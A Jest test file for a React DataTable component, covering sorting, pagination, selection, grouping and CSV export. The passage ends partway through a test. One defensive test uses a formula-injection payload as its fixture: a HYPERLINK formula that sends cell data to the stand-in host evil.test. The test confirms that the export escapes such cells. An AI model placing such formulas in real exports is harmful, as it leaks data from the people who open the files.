/**
 * DataTable<T> tests
 *
 * Covers the behaviors downstream migrations depend on:
 *   - sort toggle (asc → desc → none) reorders rows without mutating the prop
 *   - client pagination slices rows + Prev/Next + "X–Y of N"
 *   - row click fires onRowClick, but an inner action button does not
 *   - selection: per-row add/remove + select-all
 *   - CSV export serializes the sorted, all-pages rows via csv()/accessor
 *   - loading → Skeleton, error → ErrorState(+retry), empty → EmptyState
 */

import React from 'react';
import { render, screen, fireEvent, within } from '@testing-library/react';
import { DataTable, DataTableColumn, buildCsv, partitionGroups } from './DataTable';

interface Row {
  id: number;
  name: string;
  qty: number;
}

const rows: Row[] = [
  { id: 1, name: 'Charlie', qty: 30 },
  { id: 2, name: 'Alpha', qty: 10 },
  { id: 3, name: 'Bravo', qty: 20 },
];

const columns: Array<DataTableColumn<Row>> = [
  { key: 'name', header: 'Name', accessor: (r) => r.name, sortable: true },
  { key: 'qty', header: 'Qty', accessor: (r) => r.qty, sortable: true, align: 'right' },
];

function getDataRowNames(): string[] {
  const table = screen.getByTestId('data-table');
  const bodyRows = within(table).getAllByRole('row').slice(1); // drop header row
  return bodyRows.map((r) => within(r).getAllByRole('cell')[0].textContent || '');
}

describe('DataTable', () => {
  it('renders rows in source order with no sort applied', () => {
    render(<DataTable columns={columns} data={rows} rowKey={(r) => r.id} />);
    expect(getDataRowNames()).toEqual(['Charlie', 'Alpha', 'Bravo']);
  });

  it('sort toggles asc → desc → none and reorders rows', () => {
    render(<DataTable columns={columns} data={rows} rowKey={(r) => r.id} />);
    const nameHeader = screen.getByRole('button', { name: /Name/i });

    // asc
    fireEvent.click(nameHeader);
    expect(getDataRowNames()).toEqual(['Alpha', 'Bravo', 'Charlie']);
    expect(nameHeader.closest('th')).toHaveAttribute('aria-sort', 'ascending');

    // desc
    fireEvent.click(nameHeader);
    expect(getDataRowNames()).toEqual(['Charlie', 'Bravo', 'Alpha']);
    expect(nameHeader.closest('th')).toHaveAttribute('aria-sort', 'descending');

    // none → back to source order
    fireEvent.click(nameHeader);
    expect(getDataRowNames()).toEqual(['Charlie', 'Alpha', 'Bravo']);
    expect(nameHeader.closest('th')).toHaveAttribute('aria-sort', 'none');
  });

  it('does not mutate the data prop while sorting', () => {
    const snapshot = rows.map((r) => r.name);
    render(<DataTable columns={columns} data={rows} rowKey={(r) => r.id} />);
    fireEvent.click(screen.getByRole('button', { name: /Name/i }));
    expect(rows.map((r) => r.name)).toEqual(snapshot);
  });

  it('client paginates with slice + Prev/Next + "X–Y of N"', () => {
    const many: Row[] = Array.from({ length: 5 }, (_, i) => ({
      id: i + 1,
      name: `Row ${i + 1}`,
      qty: i,
    }));
    render(<DataTable columns={columns} data={many} rowKey={(r) => r.id} pageSize={2} />);

    // Page 1: rows 1–2
    expect(getDataRowNames()).toEqual(['Row 1', 'Row 2']);
    expect(screen.getByText(/1.*2.*of.*5/)).toBeInTheDocument();

    const prev = screen.getByRole('button', { name: 'Previous page' });
    const next = screen.getByRole('button', { name: 'Next page' });
    expect(prev).toBeDisabled();

    fireEvent.click(next);
    expect(getDataRowNames()).toEqual(['Row 3', 'Row 4']);

    fireEvent.click(next);
    expect(getDataRowNames()).toEqual(['Row 5']);
    expect(next).toBeDisabled();

    fireEvent.click(prev);
    expect(getDataRowNames()).toEqual(['Row 3', 'Row 4']);
  });

  it('fires onRowClick on a row click but not when an inner action button is clicked', () => {
    const onRowClick = jest.fn();
    const onAction = jest.fn();
    const cols: Array<DataTableColumn<Row>> = [
      { key: 'name', header: 'Name', accessor: (r) => r.name },
      {
        key: 'actions',
        header: 'Actions',
        render: (r) => (
          <button
            onClick={(e) => {
              e.stopPropagation();
              onAction(r.id);
            }}
          >
            Act {r.id}
          </button>
        ),
      },
    ];
    render(
      <DataTable columns={cols} data={rows} rowKey={(r) => r.id} onRowClick={onRowClick} />
    );

    // Click the inner action button → onAction fires, row click does NOT.
    fireEvent.click(screen.getByRole('button', { name: 'Act 1' }));
    expect(onAction).toHaveBeenCalledWith(1);
    expect(onRowClick).not.toHaveBeenCalled();

    // Click a plain cell → row click fires.
    fireEvent.click(screen.getByText('Charlie'));
    expect(onRowClick).toHaveBeenCalledTimes(1);
    expect(onRowClick).toHaveBeenCalledWith(rows[0]);
  });

  it('supports per-row selection add/remove and select-all', () => {
    function Harness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={columns}
          data={rows}
          rowKey={(r) => r.id}
          selection={{ selectedKeys: keys, onChange: setKeys }}
        />
      );
    }
    render(<Harness />);

    const selectAll = screen.getByLabelText('Select all rows') as HTMLInputElement;
    const row1 = screen.getByLabelText('Select row 1') as HTMLInputElement;
    const row2 = screen.getByLabelText('Select row 2') as HTMLInputElement;

    // Add one
    fireEvent.click(row1);
    expect(row1.checked).toBe(true);
    expect(row2.checked).toBe(false);

    // Remove it
    fireEvent.click(row1);
    expect(row1.checked).toBe(false);

    // Select all
    fireEvent.click(selectAll);
    expect(row1.checked).toBe(true);
    expect(row2.checked).toBe(true);
    expect((screen.getByLabelText('Select row 3') as HTMLInputElement).checked).toBe(true);

    // Deselect all
    fireEvent.click(selectAll);
    expect(row1.checked).toBe(false);
    expect(row2.checked).toBe(false);
  });

  it('clears a partial select-all when the parent reports the selection is saturated', () => {
    function Harness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={columns}
          data={rows}
          rowKey={(r) => r.id}
          selection={{
            selectedKeys: keys,
            onChange: (next) => {
              const capped = new Set<string | number>();
              next.forEach((key) => {
                if (capped.size < 2) capped.add(key);
              });
              setKeys(capped);
            },
            selectAllSaturated: (selectableKeys) =>
              keys.size >= 2 && selectableKeys.some((k) => !keys.has(k)),
          }}
        />
      );
    }
    render(<Harness />);

    const selectAll = screen.getByLabelText('Select all rows') as HTMLInputElement;
    fireEvent.click(selectAll);
    expect((screen.getByLabelText('Select row 1') as HTMLInputElement).checked).toBe(true);
    expect((screen.getByLabelText('Select row 2') as HTMLInputElement).checked).toBe(true);
    expect((screen.getByLabelText('Select row 3') as HTMLInputElement).checked).toBe(false);

    fireEvent.click(selectAll);
    expect((screen.getByLabelText('Select row 1') as HTMLInputElement).checked).toBe(false);
    expect((screen.getByLabelText('Select row 2') as HTMLInputElement).checked).toBe(false);
    expect((screen.getByLabelText('Select row 3') as HTMLInputElement).checked).toBe(false);
  });

  it('shows the bulk-actions bar only when a selection exists', () => {
    function Harness({ initial }: { initial: Set<string | number> }) {
      const [keys, setKeys] = React.useState<Set<string | number>>(initial);
      return (
        <DataTable
          columns={columns}
          data={rows}
          rowKey={(r) => r.id}
          selection={{ selectedKeys: keys, onChange: setKeys }}
          bulkActions={<button>Bulk delete</button>}
        />
      );
    }
    const { unmount } = render(<Harness initial={new Set()} />);
    expect(screen.queryByRole('button', { name: 'Bulk delete' })).not.toBeInTheDocument();
    unmount();

    render(<Harness initial={new Set([1])} />);
    expect(screen.getByRole('button', { name: 'Bulk delete' })).toBeInTheDocument();
    expect(screen.getByText('1 selected')).toBeInTheDocument();
  });

  it('buildCsv serializes header + rows using csv()/accessor and escapes special chars', () => {
    const cols: Array<DataTableColumn<Row>> = [
      { key: 'name', header: 'Name', accessor: (r) => r.name },
      { key: 'qty', header: 'Qty', csv: (r) => r.qty },
    ];
    const csv = buildCsv(cols, [
      { id: 1, name: 'Alpha', qty: 10 },
      { id: 2, name: 'Bravo, Inc', qty: 20 },
    ]);
    expect(csv).toBe('Name,Qty\nAlpha,10\n"Bravo, Inc",20');
  });

  it('buildCsv neutralizes spreadsheet formula triggers in tenant-supplied cells', () => {
    const cols: Array<DataTableColumn<Row>> = [
      { key: 'name', header: 'Name', accessor: (r) => r.name },
      { key: 'qty', header: 'Qty', csv: (r) => r.qty },
    ];
    const csv = buildCsv(cols, [
      { id: 1, name: '=HYPERLINK("http://evil.test/?d="&A1,"CLICK")', qty: 10 },
      { id: 2, name: '@rev A', qty: -5 },
    ]);
    expect(csv).toBe(
      'Name,Qty\n' +
        '"\'=HYPERLINK(""http://evil.test/?d=""&A1,""CLICK"")",10\n' +
        // -5 is a plain number: left numeric, not prefixed.
        "'@rev A,-5"
    );
  });

  it('CSV export builds a blob and triggers a download click', () => {
    const createSpy = jest
      .spyOn(URL, 'createObjectURL')
      .mockReturnValue('blob:mock');
    const revokeSpy = jest.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {});
    const clickSpy = jest
      .spyOn(HTMLAnchorElement.prototype, 'click')
      .mockImplementation(() => {});

    render(
      <DataTable
        columns={columns}
        data={rows}
        rowKey={(r) => r.id}
        csvExport={{ filename: 'rows' }}
      />
    );
    fireEvent.click(screen.getByRole('button', { name: /Export CSV/i }));

    expect(createSpy).toHaveBeenCalledTimes(1);
    expect(clickSpy).toHaveBeenCalledTimes(1);
    expect(revokeSpy).toHaveBeenCalledTimes(1);

    createSpy.mockRestore();
    revokeSpy.mockRestore();
    clickSpy.mockRestore();
  });

  it('renders Skeleton rows when loading', () => {
    render(<DataTable columns={columns} data={[]} rowKey={(r) => r.id} loading />);
    expect(screen.getAllByTestId('skeleton').length).toBeGreaterThan(0);
    // No empty state while loading.
    expect(screen.queryByTestId('empty-state')).not.toBeInTheDocument();
  });

  it('renders ErrorState with retry when error is set', () => {
    const onRetry = jest.fn();
    render(
      <DataTable
        columns={columns}
        data={[]}
        rowKey={(r) => r.id}
        error="Boom"
        onRetry={onRetry}
      />
    );
    const alert = screen.getByRole('alert');
    expect(within(alert).getByText('Boom')).toBeInTheDocument();
    fireEvent.click(within(alert).getByRole('button', { name: 'Retry' }));
    expect(onRetry).toHaveBeenCalledTimes(1);
    // The table is replaced by the error block.
    expect(screen.queryByTestId('data-table')).not.toBeInTheDocument();
  });

  it('renders EmptyState when not loading/error and data is empty', () => {
    render(
      <DataTable
        columns={columns}
        data={[]}
        rowKey={(r) => r.id}
        empty={{ title: 'Nothing here', description: 'Add some rows.' }}
      />
    );
    const empty = screen.getByTestId('empty-state');
    expect(within(empty).getByText('Nothing here')).toBeInTheDocument();
    expect(within(empty).getByText('Add some rows.')).toBeInTheDocument();
  });
});

describe('DataTable — server pagination', () => {
  // In server-pagination mode the parent owns the page window: `data` is the
  // already-paged slice, the client must not re-sort or re-slice it, Prev/Next
  // are pure callbacks into onPageChange, and Next is gated on hasNext.
  const serverRows: Row[] = [
    { id: 1, name: 'Charlie', qty: 30 },
    { id: 2, name: 'Alpha', qty: 10 },
  ];

  it('renders the data prop verbatim (no client sort) when serverPagination is set', () => {
    render(
      <DataTable
        columns={columns}
        data={serverRows}
        rowKey={(r) => r.id}
        serverPagination={{ page: 1, pageSize: 50, hasNext: true, onPageChange: jest.fn() }}
      />
    );
    // Source order preserved.
    expect(getDataRowNames()).toEqual(['Charlie', 'Alpha']);

    // Clicking a sortable header must NOT reorder the server-owned slice.
    fireEvent.click(screen.getByRole('button', { name: /Name/i }));
    expect(getDataRowNames()).toEqual(['Charlie', 'Alpha']);
  });

  it('Next calls onPageChange(page + 1); Prev calls onPageChange(page - 1)', () => {
    const onPageChange = jest.fn();
    render(
      <DataTable
        columns={columns}
        data={serverRows}
        rowKey={(r) => r.id}
        serverPagination={{ page: 3, pageSize: 50, hasNext: true, onPageChange }}
      />
    );

    const prev = screen.getByRole('button', { name: 'Previous page' });
    const next = screen.getByRole('button', { name: 'Next page' });

    fireEvent.click(next);
    expect(onPageChange).toHaveBeenLastCalledWith(4);

    fireEvent.click(prev);
    expect(onPageChange).toHaveBeenLastCalledWith(2);

    expect(onPageChange).toHaveBeenCalledTimes(2);
  });

  it('disables Prev on page 1 and disables Next when hasNext is false', () => {
    const onPageChange = jest.fn();
    const { rerender } = render(
      <DataTable
        columns={columns}
        data={serverRows}
        rowKey={(r) => r.id}
        serverPagination={{ page: 1, pageSize: 50, hasNext: true, onPageChange }}
      />
    );

    // Page 1 → Prev disabled, Next enabled (hasNext).
    expect(screen.getByRole('button', { name: 'Previous page' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Next page' })).not.toBeDisabled();

    // Last page → Next disabled (no hasNext), Prev enabled.
    rerender(
      <DataTable
        columns={columns}
        data={serverRows}
        rowKey={(r) => r.id}
        serverPagination={{ page: 2, pageSize: 50, hasNext: false, onPageChange }}
      />
    );
    expect(screen.getByRole('button', { name: 'Next page' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Previous page' })).not.toBeDisabled();

    // Clicking a disabled Next is a no-op.
    fireEvent.click(screen.getByRole('button', { name: 'Next page' }));
    expect(onPageChange).not.toHaveBeenCalled();
  });

  it('renders the server-derived "start–end" range from page/pageSize, not "of N"', () => {
    render(
      <DataTable
        columns={columns}
        data={serverRows}
        rowKey={(r) => r.id}
        serverPagination={{ page: 2, pageSize: 50, hasNext: true, onPageChange: jest.fn() }}
      />
    );
    // page 2, pageSize 50 → first row index is 51; two rows → 51–52.
    expect(screen.getByText('51–52')).toBeInTheDocument();
    // Server mode has no client total, so no "of N".
    expect(screen.queryByText(/of\s*\d/)).not.toBeInTheDocument();
  });
});

describe('DataTable — groupBy', () => {
  // groupBy is strictly additive: rows partition into ordered groups, each
  // preceded by a full-width section-header row; sorting applies WITHIN each
  // group while the group order itself stays fixed; client pagination is off.
  interface GRow {
    id: number;
    type: string;
    name: string;
    qty: number;
  }

  const grouped: GRow[] = [
    { id: 1, type: 'welding', name: 'Charlie', qty: 30 },
    { id: 2, type: 'laser', name: 'Delta', qty: 5 },
    { id: 3, type: 'welding', name: 'Alpha', qty: 20 },
    { id: 4, type: 'laser', name: 'Bravo', qty: 15 },
  ];

  const gColumns: Array<DataTableColumn<GRow>> = [
    { key: 'name', header: 'Name', accessor: (r) => r.name, sortable: true },
    { key: 'qty', header: 'Qty', accessor: (r) => r.qty, sortable: true, align: 'right' },
  ];

  // Returns the table's body rows split into the group headers (colSpan rows)
  // and the data-row first-cell texts, IN DOM ORDER.
  function getGroupedLayout(): Array<{ group?: string } | { row: string }> {
    const table = screen.getByTestId('data-table');
    const bodyRows = within(table).getAllByRole('row').slice(1); // drop the sort header
    return bodyRows.map((tr) => {
      const headerCell = tr.querySelector('td[colspan]');
      if (headerCell) return { group: headerCell.textContent || '' };
      const firstCell = within(tr).getAllByRole('cell')[0];
      return { row: firstCell.textContent || '' };
    });
  }

  it('group-header colSpan spans every rendered column', () => {
    render(
      <DataTable
        columns={gColumns}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
      />
    );
    // Two data columns, no selection → colSpan must equal 2 so the header rule
    // runs the full table width.
    screen.getAllByTestId('group-header').forEach((tr) => {
      const cell = tr.querySelector('td[colspan]') as HTMLTableCellElement;
      expect(cell).not.toBeNull();
      expect(cell.colSpan).toBe(gColumns.length);
    });
  });

  it('group-header colSpan includes the selection checkbox column when selectable', () => {
    function Harness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={gColumns}
          data={grouped}
          rowKey={(r) => r.id}
          groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
          selection={{ selectedKeys: keys, onChange: setKeys }}
        />
      );
    }
    render(<Harness />);
    // Selection adds a leading checkbox <th>/<td>, so the header must span
    // columns.length + 1 to stay flush with the body rows.
    screen.getAllByTestId('group-header').forEach((tr) => {
      const cell = tr.querySelector('td[colspan]') as HTMLTableCellElement;
      expect(cell.colSpan).toBe(gColumns.length + 1);
    });
  });

  it('renders groups in the curated order with header rows + counts', () => {
    render(
      <DataTable
        columns={gColumns}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
      />
    );

    const layout = getGroupedLayout();
    // laser group first (curated order), with 2 rows, then welding with 2 rows.
    expect(layout[0]).toEqual({ group: expect.stringContaining('Laser') });
    expect(layout[0]).toEqual({ group: expect.stringContaining('2 rows') });
    // laser rows (source order within group: Delta, Bravo)
    expect(layout[1]).toEqual({ row: 'Delta' });
    expect(layout[2]).toEqual({ row: 'Bravo' });
    expect(layout[3]).toEqual({ group: expect.stringContaining('Welding') });
    expect(layout[4]).toEqual({ row: 'Charlie' });
    expect(layout[5]).toEqual({ row: 'Alpha' });

    // Exactly two group-header rows render.
    expect(screen.getAllByTestId('group-header')).toHaveLength(2);
  });

  it('places groups not listed in `order` after the listed ones, alphabetically', () => {
    const withExtra: GRow[] = [
      ...grouped,
      { id: 5, type: 'assembly', name: 'Echo', qty: 1 },
      { id: 6, type: 'paint', name: 'Foxtrot', qty: 2 },
    ];
    render(
      <DataTable
        columns={gColumns}
        data={withExtra}
        rowKey={(r) => r.id}
        // Only welding curated; assembly/laser/paint fall after, alphabetically.
        groupBy={{ key: (r) => r.type, order: ['welding'] }}
      />
    );
    const headers = screen
      .getAllByTestId('group-header')
      .map((tr) => tr.textContent || '');
    expect(headers[0]).toContain('Welding');
    expect(headers[1]).toContain('Assembly');
    expect(headers[2]).toContain('Laser');
    expect(headers[3]).toContain('Paint');
  });

  it('sorts WITHIN each group, keeping the group order fixed', () => {
    render(
      <DataTable
        columns={gColumns}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
      />
    );

    // Sort by Name asc.
    fireEvent.click(screen.getByRole('button', { name: /Name/i }));
    const layout = getGroupedLayout();

    // Group order unchanged (laser then welding); rows sorted A→Z inside each.
    expect(layout[0]).toEqual({ group: expect.stringContaining('Laser') });
    expect(layout[1]).toEqual({ row: 'Bravo' }); // laser: Bravo < Delta
    expect(layout[2]).toEqual({ row: 'Delta' });
    expect(layout[3]).toEqual({ group: expect.stringContaining('Welding') });
    expect(layout[4]).toEqual({ row: 'Alpha' }); // welding: Alpha < Charlie
    expect(layout[5]).toEqual({ row: 'Charlie' });

    // Sort desc → within-group order flips, group order still fixed.
    fireEvent.click(screen.getByRole('button', { name: /Name/i }));
    const desc = getGroupedLayout();
    expect(desc[0]).toEqual({ group: expect.stringContaining('Laser') });
    expect(desc[1]).toEqual({ row: 'Delta' });
    expect(desc[2]).toEqual({ row: 'Bravo' });
    expect(desc[3]).toEqual({ group: expect.stringContaining('Welding') });
    expect(desc[4]).toEqual({ row: 'Charlie' });
    expect(desc[5]).toEqual({ row: 'Alpha' });
  });

  it('does not mutate the data prop when grouped + sorted', () => {
    const snapshot = grouped.map((r) => `${r.type}:${r.name}`);
    render(
      <DataTable
        columns={gColumns}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
      />
    );
    fireEvent.click(screen.getByRole('button', { name: /Name/i }));
    expect(grouped.map((r) => `${r.type}:${r.name}`)).toEqual(snapshot);
  });

  it('uses a custom `header` renderer when provided', () => {
    render(
      <DataTable
        columns={gColumns}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{
          key: (r) => r.type,
          order: ['laser', 'welding'],
          header: (k, rs) => `${k.toUpperCase()} — ${rs.length}`,
        }}
      />
    );
    const headers = screen.getAllByTestId('group-header').map((tr) => tr.textContent);
    expect(headers[0]).toBe('LASER — 2');
    expect(headers[1]).toBe('WELDING — 2');
  });

  it('disables client pagination when grouped (renders all groups)', () => {
    const many: GRow[] = Array.from({ length: 8 }, (_, i) => ({
      id: i + 1,
      type: i % 2 === 0 ? 'laser' : 'welding',
      name: `Row ${i + 1}`,
      qty: i,
    }));
    render(
      <DataTable
        columns={gColumns}
        data={many}
        rowKey={(r) => r.id}
        pageSize={2}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
      />
    );
    // All 8 rows + 2 group headers render; no Prev/Next pagination footer.
    expect(screen.getByText('Row 1')).toBeInTheDocument();
    expect(screen.getByText('Row 8')).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Next page' })).not.toBeInTheDocument();
  });

  it('exports ALL rows flat when grouped (group key naturally appears as a column)', () => {
    const createSpy = jest.spyOn(URL, 'createObjectURL').mockReturnValue('blob:mock');
    const revokeSpy = jest.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {});
    const clickSpy = jest
      .spyOn(HTMLAnchorElement.prototype, 'click')
      .mockImplementation(() => {});
    const csvCols: Array<DataTableColumn<GRow>> = [
      { key: 'type', header: 'Type', accessor: (r) => r.type },
      ...gColumns,
    ];

    render(
      <DataTable
        columns={csvCols}
        data={grouped}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
        csvExport={{ filename: 'grouped' }}
      />
    );
    fireEvent.click(screen.getByRole('button', { name: /Export CSV/i }));
    expect(createSpy).toHaveBeenCalledTimes(1);
    expect(clickSpy).toHaveBeenCalledTimes(1);

    createSpy.mockRestore();
    revokeSpy.mockRestore();
    clickSpy.mockRestore();
  });

  it('keeps selection + select-all working across groups', () => {
    function Harness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={gColumns}
          data={grouped}
          rowKey={(r) => r.id}
          groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
          selection={{ selectedKeys: keys, onChange: setKeys }}
        />
      );
    }
    render(<Harness />);
    const selectAll = screen.getByLabelText('Select all rows') as HTMLInputElement;
    fireEvent.click(selectAll);
    // All four rows across both groups become selected.
    [1, 2, 3, 4].forEach((id) => {
      expect((screen.getByLabelText(`Select row ${id}`) as HTMLInputElement).checked).toBe(true);
    });
  });

  it('renders EmptyState (not group headers) when grouped data is empty', () => {
    render(
      <DataTable
        columns={gColumns}
        data={[]}
        rowKey={(r) => r.id}
        groupBy={{ key: (r) => r.type, order: ['laser', 'welding'] }}
        empty={{ title: 'No rows' }}
      />
    );
    expect(screen.getByTestId('empty-state')).toBeInTheDocument();
    expect(screen.queryByTestId('group-header')).not.toBeInTheDocument();
  });

  // ---- Regression guard: groupBy is purely additive. ----
  // With groupBy OMITTED the table must behave EXACTLY as it did before the
  // feature existed: no group-header rows, no full-width colSpan cells, rows in
  // flat source order, and client pagination still slicing as usual. This is the
  // contract that the feature didn't change the ungrouped code path.
  it('renders identically to the pre-feature table when groupBy is undefined', () => {
    render(
      <DataTable columns={gColumns} data={grouped} rowKey={(r) => r.id} />
    );

    // No grouping chrome at all.
    expect(screen.queryByTestId('group-header')).not.toBeInTheDocument();
    const table = screen.getByTestId('data-table');
    expect(table.querySelector('td[colspan]')).toBeNull();

    // Every data row renders, in flat SOURCE order (no partitioning).
    const layout = getGroupedLayout();
    expect(layout).toEqual([
      { row: 'Charlie' },
      { row: 'Delta' },
      { row: 'Alpha' },
      { row: 'Bravo' },
    ]);
  });

  it('still client-paginates (groupBy undefined) — grouping does not leak in', () => {
    const many: GRow[] = Array.from({ length: 5 }, (_, i) => ({
      id: i + 1,
      type: i % 2 === 0 ? 'laser' : 'welding',
      name: `Row ${i + 1}`,
      qty: i,
    }));
    // Same data shape as the grouped pagination test, but WITHOUT groupBy:
    // pageSize must take effect (only the first 2 rows render) and the Next
    // button must exist — i.e. the ungrouped pagination path is unchanged.
    render(
      <DataTable columns={gColumns} data={many} rowKey={(r) => r.id} pageSize={2} />
    );
    expect(screen.getByText('Row 1')).toBeInTheDocument();
    expect(screen.getByText('Row 2')).toBeInTheDocument();
    expect(screen.queryByText('Row 3')).not.toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Next page' })).toBeInTheDocument();
    expect(screen.queryByTestId('group-header')).not.toBeInTheDocument();
  });
});

describe('partitionGroups', () => {
  const rows = [
    { t: 'b', n: 1 },
    { t: 'a', n: 2 },
    { t: 'c', n: 3 },
    { t: 'a', n: 4 },
  ];

  it('orders by `order`, then leftover groups alphabetically, preserving row order', () => {
    const groups = partitionGroups(rows, (r) => r.t, ['c']);
    expect(groups.map((g) => g.key)).toEqual(['c', 'a', 'b']);
    // `a` group preserves source row order (n:2 before n:4).
    expect(groups[1].rows.map((r) => r.n)).toEqual([2, 4]);
  });

  it('falls back to all-alphabetical when no `order` is given', () => {
    const groups = partitionGroups(rows, (r) => r.t);
    expect(groups.map((g) => g.key)).toEqual(['a', 'b', 'c']);
  });
});

describe('DataTable — rowClassName', () => {
  it('applies per-row classes to the <tr> (and only where the predicate returns one)', () => {
    render(
      <DataTable
        columns={columns}
        data={rows}
        rowKey={(r) => r.id}
        rowClassName={(r) => (r.qty >= 20 ? 'opacity-60' : '')}
      />
    );
    const table = screen.getByTestId('data-table');
    const bodyRows = within(table).getAllByRole('row').slice(1);
    // Charlie (30) and Bravo (20) dimmed; Alpha (10) not.
    const byName = (name: string) => bodyRows.find((r) => within(r).queryByText(name));
    expect(byName('Charlie')).toHaveClass('opacity-60');
    expect(byName('Bravo')).toHaveClass('opacity-60');
    expect(byName('Alpha')).not.toHaveClass('opacity-60');
  });
});


test('external grouped sorting preserves server row order without a duplicate pager', () => {
  const changed = jest.fn();
  render(<DataTable columns={columns} data={rows} rowKey={row => row.id} manualSorting sort={{ key: 'name', dir: 'asc' }} onSortChange={changed} csvExport={{ filename: 'loaded', label: 'Export loaded rows' }} />);
  expect(getDataRowNames()).toEqual(['Charlie', 'Alpha', 'Bravo']);
  fireEvent.click(screen.getByRole('button', { name: /Name/i }));
  expect(changed).toHaveBeenCalledWith({ key: 'name', dir: 'desc' });
  expect(screen.queryByRole('button', { name: 'Next page' })).not.toBeInTheDocument();
  expect(screen.getByRole('button', { name: 'Export loaded rows' })).toBeInTheDocument();
});

test('both server paging directions are disabled while a page request is pending', () => {
  render(<DataTable columns={columns} data={rows} rowKey={row => row.id} serverPagination={{ page: 2, pageSize: 50, hasNext: true, onPageChange: jest.fn(), loading: true }} />);
  expect(screen.getByRole('button', { name: 'Previous page' })).toBeDisabled();
  expect(screen.getByRole('button', { name: 'Next page' })).toBeDisabled();
});

// ---- isRowSelectable: some rows can be selected, some cannot. ----
// The predicate drives BOTH the per-row checkbox (a non-selectable row renders
// none) AND the select-all set (only selectable visible rows; checked /
// indeterminate computed over them). Absent, every row stays selectable — the
// pre-existing tests above are the no-change guard for that path.
describe('DataTable — isRowSelectable', () => {
  // Alpha (qty 10) is the only row the predicate refuses.
  const selectableRow = (r: Row) => r.qty >= 20;

  function Harness({
    initial = new Set<string | number>(),
    onChange,
    predicate = selectableRow,
    data = rows,
    onRowClick,
    labels = false,
  }: {
    initial?: Set<string | number>;
    onChange?: (keys: Set<string | number>) => void;
    predicate?: (r: Row) => boolean;
    data?: Row[];
    onRowClick?: (r: Row) => void;
    labels?: boolean;
  }) {
    const [keys, setKeys] = React.useState<Set<string | number>>(initial);
    return (
      <DataTable
        columns={columns}
        data={data}
        rowKey={(r) => r.id}
        onRowClick={onRowClick}
        isRowSelectable={predicate}
        rowSelectionLabel={labels ? (r) => `Select ${r.name}` : undefined}
        selectAllLabel={labels ? 'Select all eligible rows' : undefined}
        selection={{
          selectedKeys: keys,
          onChange: (next) => {
            onChange?.(next);
            setKeys(next);
          },
        }}
      />
    );
  }

  const checkbox = (label: string) => screen.getByLabelText(label) as HTMLInputElement;

  it('renders a checkbox only on selectable rows (an empty cell on the rest)', () => {
    render(<Harness />);
    expect(screen.getByLabelText('Select row 1')).toBeInTheDocument(); // Charlie 30
    expect(screen.getByLabelText('Select row 3')).toBeInTheDocument(); // Bravo 20
    expect(screen.queryByLabelText('Select row 2')).not.toBeInTheDocument(); // Alpha 10

    // The non-selectable row keeps its leading cell so the columns stay aligned.
    const table = screen.getByTestId('data-table');
    const alphaRow = within(table)
      .getAllByRole('row')
      .find((r) => within(r).queryByText('Alpha'))!;
    const cells = within(alphaRow).getAllByRole('cell');
    expect(cells).toHaveLength(columns.length + 1);
    expect(within(cells[0]).queryByRole('checkbox')).not.toBeInTheDocument();
    expect(cells[0]).toHaveTextContent('Not selectable');
  });

  it('select-all adds only the selectable rows and checks once they are all selected', () => {
    const onChange = jest.fn();
    render(<Harness onChange={onChange} />);
    const selectAll = checkbox('Select all rows');
    expect(selectAll.checked).toBe(false);

    fireEvent.click(selectAll);
    expect(onChange).toHaveBeenLastCalledWith(new Set([1, 3]));
    expect(checkbox('Select row 1').checked).toBe(true);
    expect(checkbox('Select row 3').checked).toBe(true);
    // Every SELECTABLE row is selected, so select-all reads checked even though
    // Alpha (unselectable) is not in the set.
    expect(selectAll.checked).toBe(true);
    expect(selectAll.indeterminate).toBe(false);

    // A second click clears the selectable rows.
    fireEvent.click(selectAll);
    expect(onChange).toHaveBeenLastCalledWith(new Set());
    expect(selectAll.checked).toBe(false);
  });

  it('computes indeterminate over the selectable rows only', () => {
    render(<Harness />);
    fireEvent.click(checkbox('Select row 1'));
    const selectAll = checkbox('Select all rows');
    expect(selectAll.checked).toBe(false);
    expect(selectAll.indeterminate).toBe(true);
    fireEvent.click(checkbox('Select row 3'));
    expect(selectAll.checked).toBe(true);
    expect(selectAll.indeterminate).toBe(false);
  });

  it('ignores a stale key for a row that is no longer selectable', () => {
    // Key 2 (Alpha) arrives pre-selected but the predicate refuses it: it must not
    // count toward select-all, and select-all must not drop keys it does not own.
    const onChange = jest.fn();
    render(<Harness initial={new Set([2])} onChange={onChange} />);
    const selectAll = checkbox('Select all rows');
    expect(selectAll.checked).toBe(false);
    expect(selectAll.indeterminate).toBe(false);
    fireEvent.click(selectAll);
    expect(onChange).toHaveBeenLastCalledWith(new Set([2, 1, 3]));
  });

  it('disables select-all when no visible row is selectable', () => {
    render(<Harness predicate={() => false} />);
    const selectAll = checkbox('Select all rows');
    expect(selectAll).toBeDisabled();
    expect(screen.queryByLabelText(/^Select row/)).not.toBeInTheDocument();
  });

  it('keeps the header enabled when the predicate is absent (no behavior change)', () => {
    function Plain() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={columns}
          data={rows}
          rowKey={(r) => r.id}
          selection={{ selectedKeys: keys, onChange: setKeys }}
        />
      );
    }
